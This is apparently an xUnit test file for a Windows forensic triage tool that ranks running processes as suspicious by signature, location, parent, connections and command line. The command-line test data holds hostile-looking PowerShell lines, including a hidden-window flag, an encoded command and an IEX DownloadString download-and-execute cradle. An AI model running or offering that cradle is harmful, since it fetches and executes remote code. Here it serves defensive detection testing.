using WinDFIR.Core.Analysis;
using WinDFIR.Core.Entities;
using WinDFIR.Core.Triage;
using WinDFIR.Providers;
using WinDFIR.UI.ViewModels;
using Xunit;

namespace WinDFIR.Tests;

public class SuspiciousProcessesTests
{
    private static readonly DateTime T0 = new(2026, 12, 24, 9, 0, 0, DateTimeKind.Utc);

    private static RunningProcessFacts Facts(string image, string parent = "", string commandLine = "", string integrity = "Medium",
        string signature = "Verified") => new(1234, image, commandLine, parent, integrity, signature);

    private static List<string> Codes(RunningProcessFacts facts, string[]? remotes = null, string[]? crossView = null) =>
        SuspicionRules.Assess(facts, remotes ?? Array.Empty<string>(), crossView ?? Array.Empty<string>()).Select(r => r.Code).ToList();

    [Fact]
    public void SignedWindowsProgram_HasNoReason() =>
        Assert.Empty(Codes(Facts(@"C:\Windows\System32\svchost.exe", parent: @"C:\Windows\System32\services.exe")));

    [Fact]
    public void CatalogSignedWindowsProgram_IsNotCountedAsUnsigned() =>
        Assert.Empty(Codes(Facts(@"C:\Windows\System32\notepad.exe", signature: "NotSigned")));

    [Fact]
    public void StoreAppSignedByItsPackage_IsNotCountedAsUnsigned() =>
        Assert.Empty(Codes(Facts(@"C:\Program Files\WindowsApps\Microsoft.WidgetsPlatformRuntime_1.6.23.0_x64__8wekyb3d8bbwe\WidgetService\WidgetService.exe",
            signature: "NotSigned")));

    [Fact]
    public void UnsignedProgramInDownloads_IsMedium()
    {
        var reasons = SuspicionRules.Assess(Facts(@"C:\Users\bob\Downloads\invoice.exe", signature: "NotSigned"),
            Array.Empty<string>(), Array.Empty<string>());

        Assert.Equal(new[] { SuspicionRules.StagingFolder, SuspicionRules.NotSigned }, reasons.Select(r => r.Code));
        Assert.Equal(SuspicionLevel.Medium, SuspiciousProcesses.LevelFor(reasons.Sum(r => r.Weight)));
        Assert.Contains(@"Users\*\Downloads", reasons[0].Text);
    }

    [Fact]
    public void SystemProgramNameOutsideSystem32_IsMasquerading()
    {
        Assert.Contains(SuspicionRules.Masquerading, Codes(Facts(@"C:\Users\Public\svchost.exe")));
        Assert.Contains(SuspicionRules.Masquerading, Codes(Facts(@"C:\Windows\svchost.exe")));
        Assert.DoesNotContain(SuspicionRules.Masquerading, Codes(Facts(@"C:\Windows\SysWOW64\rundll32.exe")));
    }

    [Fact]
    public void WordStartingPowerShell_IsReported() =>
        Assert.Contains(SuspicionRules.OfficeSpawnedShell, Codes(Facts(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent: @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")));

    [Fact]
    public void SvchostNotStartedByServices_IsReported()
    {
        Assert.Contains(SuspicionRules.SvchostParent, Codes(Facts(@"C:\Windows\System32\svchost.exe", parent: @"C:\Windows\explorer.exe")));
        Assert.DoesNotContain(SuspicionRules.SvchostParent, Codes(Facts(@"C:\Windows\System32\svchost.exe"))); // parent unknown
    }

    [Theory]
    [InlineData("powershell.exe -nop -w hidden -c calc", true)]
    [InlineData("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", true)]
    [InlineData("powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"", true)]
    [InlineData("powershell.exe -File C:\\scripts\\backup.ps1 -Verbose", false)]
    [InlineData("\"C:\\Program Files\\App\\app.exe\" --enable-features=x", false)]
    public void CommandLinePatterns(string commandLine, bool expected) =>
        Assert.Equal(expected, SuspicionRules.MatchesCommandLine(commandLine));

    [Fact]
    public void ElevatedProgramFromAUserFolder_IsReported_ButNotDefenderInProgramData()
    {
        Assert.Contains(SuspicionRules.PrivilegedFromUserFolder,
            Codes(Facts(@"C:\Users\bob\AppData\Roaming\upd\upd.exe", integrity: "System")));
        Assert.Empty(Codes(Facts(@"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1\MsMpEng.exe", integrity: "System")));
    }

    [Fact]
    public void BadSignature_CountsEvenUnderWindows() =>
        Assert.Contains(SuspicionRules.BadSignature, Codes(Facts(@"C:\Windows\System32\drivers\x.exe", signature: "BadSignature")));

    [Theory]
    [InlineData("203.0.113.9:443", true)]
    [InlineData("[2606:4700::1111]:443", true)]
    [InlineData("10.1.2.3:445", false)]
    [InlineData("172.20.0.1:80", false)]
    [InlineData("192.168.1.1:53", false)]
    [InlineData("100.64.0.1:443", false)]
    [InlineData("127.0.0.1:8080", false)]
    [InlineData("[fe80::1]:443", false)]
    [InlineData("[::ffff:10.0.0.1]:443", false)]
    [InlineData("0.0.0.0:0", false)]
    [InlineData("*:*", false)]
    public void IsPublic(string endpoint, bool expected) => Assert.Equal(expected, SuspiciousProcesses.IsPublic(endpoint));

    [Fact]
    public void Rank_UsesRunningProcessesOnly_AndAddsConnectionsAndCrossViewFindings()
    {
        var dropper = Start(2000, "invoice.exe", @"C:\Users\bob\Downloads\invoice.exe", "NotSigned");
        var exited = Start(3000, "old.exe", @"C:\Users\bob\Downloads\old.exe", "NotSigned");
        var stop = new ActivityEvent
        {
            Category = "Process", Action = "Stop", Timestamp = T0.AddMinutes(1), SubjectProcess = exited.SubjectProcess,
            Evidence = new List<EvidenceRef> { new("LiveProcessProvider", "PID:3000") }, Fields = new Dictionary<string, object>()
        };
        var browser = Start(4000, "chrome.exe", @"C:\Program Files\Google\Chrome\Application\chrome.exe", "Verified");

        var ranked = SuspiciousProcesses.Rank(
            new[] { dropper, exited, stop, browser },
            new[] { Connection(2000, "203.0.113.9:443", "Established"), Connection(4000, "192.168.1.1:443", "Established") },
            new[] { LiveCrossView.ToEvent(new LiveCrossViewFinding(LiveCrossView.ImageMissingOnDisk, 2000, "x", "invoice.exe", "d"), T0) });

        var only = Assert.Single(ranked);
        Assert.Equal(2000, only.Facts.Pid);
        Assert.Equal(SuspicionLevel.High, only.Level);
        Assert.Contains(only.Reasons, r => r.Code == SuspicionRules.PublicConnection && r.Text.Contains("203.0.113.9:443"));
        Assert.Contains(only.Reasons, r => r.Code == SuspicionRules.CrossView && r.Text.Contains(LiveCrossView.ImageMissingOnDisk));
    }

    [Fact]
    public void ClosedConnection_DoesNotCount()
    {
        var open = Connection(2000, "203.0.113.9:443", "Established");
        var closed = new ActivityEvent
        {
            Category = "Network", Action = "Disconnect", Timestamp = T0.AddMinutes(1), ObjectNetworkFlow = open.ObjectNetworkFlow,
            Evidence = new List<EvidenceRef> { new("NetConnectionProvider", "x") },
            Fields = new Dictionary<string, object> { ["ProcessId"] = 2000, ["RemoteEndpoint"] = "203.0.113.9:443", ["State"] = "Unknown" }
        };

        Assert.Empty(SuspiciousProcesses.PublicRemotesByPid(new[] { open, closed }));
    }

    [Fact]
    public void Details_ACraftedCommandLineCannotForgeAnotherLine()
    {
        var start = Start(2000, "invoice.exe", @"C:\Users\bob\Downloads\invoice.exe", "NotSigned");
        start.Fields["CommandLine"] = "invoice.exe\r\n  +0  Verified by the vendor\u2028Signature:    Verified";
        var process = Assert.Single(SuspiciousProcesses.Rank(new[] { start }, Array.Empty<ActivityEvent>(), Array.Empty<ActivityEvent>()));

        var details = SuspiciousNowViewModel.FormatDetails(process);

        var lines = details.Split(Environment.NewLine);
        Assert.Single(lines, l => l.StartsWith("Command line:", StringComparison.Ordinal));
        Assert.DoesNotContain(lines, l => l.StartsWith("  +0", StringComparison.Ordinal));
        Assert.Single(lines, l => l.StartsWith("Signature:", StringComparison.Ordinal));
    }

    [Theory]
    [InlineData(0x80096010u, SuspicionRules.BadSignature)]   // TRUST_E_BAD_DIGEST: tampered after signing
    [InlineData(0x800B0109u, SuspicionRules.BadSignature)]   // CERT_E_UNTRUSTEDROOT: self-signed
    [InlineData(0x800B010Cu, SuspicionRules.BadSignature)]   // CERT_E_REVOKED
    [InlineData(0x800B0101u, SuspicionRules.WeakSignature)]  // CERT_E_EXPIRED
    [InlineData(0x80092026u, SuspicionRules.WeakSignature)]  // anything else: could not be verified
    public void FailedSignatureChecks_AreCounted(uint hresult, string expected)
    {
        var status = LiveProcessAuthenticodeHelper.MapWinVerifyHr(unchecked((int)hresult));

        Assert.Contains(expected, Codes(Facts(@"C:\Users\bob\Downloads\tool.exe", signature: status)));
    }

    [Fact]
    public void TamperedFile_WeighsMoreThanAnUnsignedOne()
    {
        int Score(string signature) => SuspicionRules.Assess(Facts(@"C:\Tools\tool.exe", signature: signature),
            Array.Empty<string>(), Array.Empty<string>()).Sum(r => r.Weight);

        Assert.True(Score(LiveProcessAuthenticodeHelper.MapWinVerifyHr(unchecked((int)0x80096010))) > Score("NotSigned"));
    }

    [Fact]
    public void LiveSession_IgnoresProcessesRestoredFromTheLastSession()
    {
        var sessionStart = T0.AddDays(1);
        var restored = Start(2000, "invoice.exe", @"C:\Users\bob\Downloads\invoice.exe", "NotSigned", collectedAt: T0);
        var current = Start(2100, "new.exe", @"C:\Users\bob\Downloads\new.exe", "NotSigned", collectedAt: sessionStart.AddMinutes(1));
        var events = new[] { restored, current };

        var live = Assert.Single(SuspiciousProcesses.Rank(events, Array.Empty<ActivityEvent>(), Array.Empty<ActivityEvent>(), sessionStart));
        Assert.Equal(2100, live.Facts.Pid);
        Assert.Equal(1, SuspiciousProcesses.CountRunning(events, sessionStart));
        Assert.Equal(2, SuspiciousProcesses.Rank(events, Array.Empty<ActivityEvent>(), Array.Empty<ActivityEvent>()).Count); // snapshot
    }

    [Fact]
    public void CrossViewFinding_AboutAnEarlierProcessWithTheSamePid_IsNotAttached()
    {
        var current = Start(2000, "notepad2.exe", @"C:\Tools\notepad2.exe", "Verified");
        var earlier = T0.AddMinutes(-30).ToFileTimeUtc();
        var finding = LiveCrossView.ToEvent(
            new LiveCrossViewFinding(LiveCrossView.ImageMissingOnDisk, 2000, "x", @"C:\Temp\gone.exe (PID 2000)", "d", earlier), T0);
        var stopOfEarlier = Stop(new ProcessKey(1, 2000, T0.AddMinutes(-30)));

        var ranked = SuspiciousProcesses.Rank(new[] { current, stopOfEarlier }, Array.Empty<ActivityEvent>(), new[] { finding });

        Assert.Empty(ranked); // not on the new process, and the process it was about has exited
    }

    [Fact]
    public void CrossViewFinding_WithTheSameCreateTime_IsAttached()
    {
        var current = Start(2000, "gone.exe", @"C:\Tools\gone.exe", "Verified");
        var finding = LiveCrossView.ToEvent(
            new LiveCrossViewFinding(LiveCrossView.ImageMissingOnDisk, 2000, "x", "gone.exe", "d", T0.ToFileTimeUtc()), T0.AddMinutes(1));

        var row = Assert.Single(SuspiciousProcesses.Rank(new[] { current }, Array.Empty<ActivityEvent>(), new[] { finding }));
        Assert.Same(current, row.StartEvent);
        Assert.Contains(row.Reasons, r => r.Code == SuspicionRules.CrossView);
    }

    [Fact]
    public void HiddenProcess_GetsARowOfItsOwn_PointingAtTheFinding()
    {
        var hidden = LiveCrossView.ToEvent(new LiveCrossViewFinding(LiveCrossView.HiddenFromProcessList, 6666, "1",
            @"C:\ProgramData\x\svc.exe (PID 6666)", "d", T0.ToFileTimeUtc(), @"C:\ProgramData\x\svc.exe"), T0.AddMinutes(1));
        var connection = LiveCrossView.ToEvent(new LiveCrossViewFinding(LiveCrossView.ConnectionOwnerNotListed, 6666, "TCP|a",
            "TCP a (PID 6666)", "d"), T0.AddMinutes(1));

        var row = Assert.Single(SuspiciousProcesses.Rank(Array.Empty<ActivityEvent>(), Array.Empty<ActivityEvent>(), new[] { hidden, connection }));

        Assert.Equal(6666, row.Facts.Pid);
        Assert.Equal("svc.exe", row.Name);
        Assert.Equal(@"C:\ProgramData\x\svc.exe", row.Facts.ImagePath);
        Assert.Equal(SuspicionLevel.High, row.Level);
        Assert.Same(hidden, row.StartEvent);
        Assert.Contains(row.Reasons, r => r.Code == SuspicionRules.CrossView && r.Text.Contains(LiveCrossView.ConnectionOwnerNotListed));
        Assert.Contains("Started (UTC): 2026-12-24 09:00:00", SuspiciousNowViewModel.FormatDetails(row));
    }

    [Fact]
    public void Summary_SaysWhenTheIndexDroppedEventsOrTheRefreshFailed()
    {
        Assert.DoesNotContain("dropped", SuspiciousNowViewModel.FormatSummary(10, 0, 1, 2, 3, 0, null));
        Assert.Contains("dropped 500 old event(s)", SuspiciousNowViewModel.FormatSummary(10, 0, 1, 2, 3, 500, null));
        Assert.Contains("Last refresh failed (boom)", SuspiciousNowViewModel.FormatSummary(10, 0, 1, 2, 3, 0, "boom"));
    }

    private static ActivityEvent Stop(ProcessKey key) => new()
    {
        Category = "Process", Action = "Stop", Timestamp = T0, SubjectProcess = key,
        Evidence = new List<EvidenceRef> { new("LiveProcessProvider", $"PID:{key.ProcessId}") }, Fields = new Dictionary<string, object>()
    };

    private static ActivityEvent Start(uint pid, string name, string image, string signature, DateTime? collectedAt = null) => new()
    {
        Category = "Process",
        Action = "Start",
        Timestamp = T0,
        SubjectProcess = new ProcessKey(1, pid, T0),
        Evidence = new List<EvidenceRef> { new("LiveProcessProvider", $"PID:{pid}", null, collectedAt) },
        Fields = new Dictionary<string, object>
        {
            ["ProcessName"] = name,
            ["ImagePath"] = image,
            ["AuthenticodeStatus"] = signature,
            ["Integrity"] = "Medium",
            ["ParentImagePath"] = @"C:\Windows\explorer.exe"
        }
    };

    private static ActivityEvent Connection(int pid, string remote, string state) => new()
    {
        Category = "Network",
        Action = "Connect",
        Timestamp = T0,
        ObjectNetworkFlow = new NetworkFlowKey("TCP", "10.0.0.5:50000", remote, (uint)pid, T0),
        Evidence = new List<EvidenceRef> { new("NetConnectionProvider", "x") },
        Fields = new Dictionary<string, object> { ["ProcessId"] = pid, ["RemoteEndpoint"] = remote, ["State"] = state }
    };
}
